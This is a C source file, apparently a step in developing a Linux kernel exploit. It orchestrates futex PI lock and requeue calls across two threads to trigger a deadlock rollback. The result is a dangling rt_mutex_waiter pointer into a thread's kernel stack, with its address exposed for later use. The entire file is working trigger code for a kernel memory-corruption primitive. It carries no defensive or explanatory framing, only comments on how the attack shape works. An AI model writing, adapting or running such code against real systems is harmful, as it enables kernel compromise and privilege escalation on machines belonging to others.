/* geo_probe3 -- trigger the -EDEADLK rollback and leave the stale
 * pi_blocked_on in place, so the host can read the exact address of the
 * dangling struct rt_mutex_waiter out of the task_struct.
 *
 * Shape is the exploit's: W owns inner and blocks in WAIT_REQUEUE_PI(park ->
 * target) with a timeout; O owns target and blocks on inner; main requeues
 * W onto target, which closes the cycle.  W then times out, so it is back in
 * userspace with pi_blocked_on still pointing at its own kernel stack; it must
 * not make another syscall or that stack slot is gone.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <linux/futex.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

static uint32_t g_inner, g_park, g_target;
static volatile int g_w_tid, g_w_ready, g_o_started, g_w_returned;

static long fx(uint32_t *u, int op, uint32_t v, void *t, uint32_t *u2, uint32_t v3)
{ return syscall(SYS_futex, u, op, v, t, u2, v3); }

static void *waiter(void *a)
{
	(void)a;
	prctl(PR_SET_NAME, "glwait", 0, 0, 0);
	g_w_tid = (int)syscall(SYS_gettid);
	g_inner = 0;
	long r = fx(&g_inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	printf("[g3] W LOCK_PI(inner)=%ld e=%d\n", r, errno);
	g_w_ready = 1;
	while (!g_o_started)
		;
	struct timespec ts;
	clock_gettime(CLOCK_MONOTONIC, &ts);
	ts.tv_sec += 1;
	r = fx(&g_park, FUTEX_WAIT_REQUEUE_PI, 0, &ts, &g_target, 0);
	printf("[g3] W WAIT_REQUEUE_PI=%ld e=%d\n", r, errno);
	g_w_returned = 1;
	for (;;)
		__asm__ __volatile__("yield" ::: "memory");
	return NULL;
}

static void *owner(void *a)
{
	(void)a;
	prctl(PR_SET_NAME, "glown", 0, 0, 0);
	g_target = 0;
	long r = fx(&g_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	printf("[g3] O LOCK_PI(target)=%ld e=%d\n", r, errno);
	g_o_started = 1;
	usleep(30000);
	r = fx(&g_inner, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
	printf("[g3] O LOCK_PI(inner)=%ld e=%d\n", r, errno);
	return NULL;
}

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[g3] start pid=%d\n", (int)getpid());
	pthread_t w, o;
	pthread_create(&w, NULL, waiter, NULL);
	while (!g_w_ready)
		usleep(1000);
	pthread_create(&o, NULL, owner, NULL);
	while (!g_o_started)
		usleep(1000);
	usleep(100000);

	errno = 0;
	long r = fx(&g_park, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &g_target, g_park);
	printf("[g3] CMP_REQUEUE_PI=%ld e=%d (%s)\n", r, errno, strerror(errno));
	for (int i = 0; i < 200 && !g_w_returned; i++)
		usleep(10000);
	printf("[g3] W returned, ready\n");
	for (;;)
		sleep(5);
	return 0;
}
